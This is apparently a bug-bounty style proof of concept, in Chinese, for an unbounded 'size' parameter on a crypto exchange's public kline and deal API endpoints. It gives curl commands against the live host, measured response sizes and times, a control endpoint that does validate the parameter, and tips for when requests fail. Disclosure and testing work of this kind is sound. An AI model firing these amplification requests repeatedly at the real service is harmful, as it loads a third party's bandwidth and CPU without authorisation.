# basekx m/kline size 无上下限 → 资源放大

## 前置
- 无需账号 / Token，公网可达
- 只读 GET，低频单发即可定性（不要并发压测）

## 1) 基线（不带 size）
curl -s -o /dev/null -w '%{http_code} %{size_download}B %{time_total}s\n' \
  'https://www.basekx.com/futures/fapi/market/v1/public/m/kline?symbol=btc_usdt&interval=1m'

→ 200 51206B 4.5s

## 2) 放大（size=-1）
curl -s -o /dev/null -w '%{http_code} %{size_download}B %{time_total}s\n' \
  'https://www.basekx.com/futures/fapi/market/v1/public/m/kline?symbol=btc_usdt&interval=1m&size=-1'

→ 200 1480099B 17.4s（约 28.9 倍）

python requests 连测（同一路径只改 size）：
| size | 状态 | 体积 | 耗时 |
|---|---|---|---|
| 不传 | 200 | 51206B | 4.0s |
| 0 | 200 | 1479895B | 4.6s |
| -1 | 200 | 1479895B | 5.4s |
| 100000 | 200 | 1479895B | 5.8s |
| 2147483647 | 200 | 1479895B | 5.3s |

响应首字节：{"code":200,"data":[{"open":75775.1,"high":75775.1,...（全量历史，最早时间从 1794099600000 起）

## 3) 同族 m/deal 同样缺边界
GET /futures/fapi/market/v1/public/m/deal?symbol=btc_usdt&size=-1&num=10
→ 200 50945B（size=10 时约 1001B；size=0/-1/-2 → 50945~53890B）

## 4) 阳性对照：Spring 面 q/kline 有 @Max
GET /futures/fapi/market/v1/public/q/kline?symbol=btc_usdt&interval=1m&limit=2000
→ 200 74B {"code":-1,"msg":"{javax.validation.constraints.Max.message}"}
说明 m/*（Tomcat 后端）与 q/*（Spring 面）走不同校验链，缺陷只在 m/*。

## 判据
- 同一路径只改 size，响应体从约 51KB 跳到约 1.48MB，且服务端处理时间显著上升
- size 为负 / 0 / 超大值均不被拒绝（200 而非 400）
- 数据本身为公开行情，无 PII/资金影响；风险点是带宽与 CPU 可被重复放大

## 失败时的常见原因
- 400 invalid param：该实例已加参数校验（版本差异）
- 200 但 size 未生效：参数名不是 size（同族 Spring 面用 limit），先从前端 bundle 确认
- 429/挑战页：WAF 限速，降低频率；单发即可定性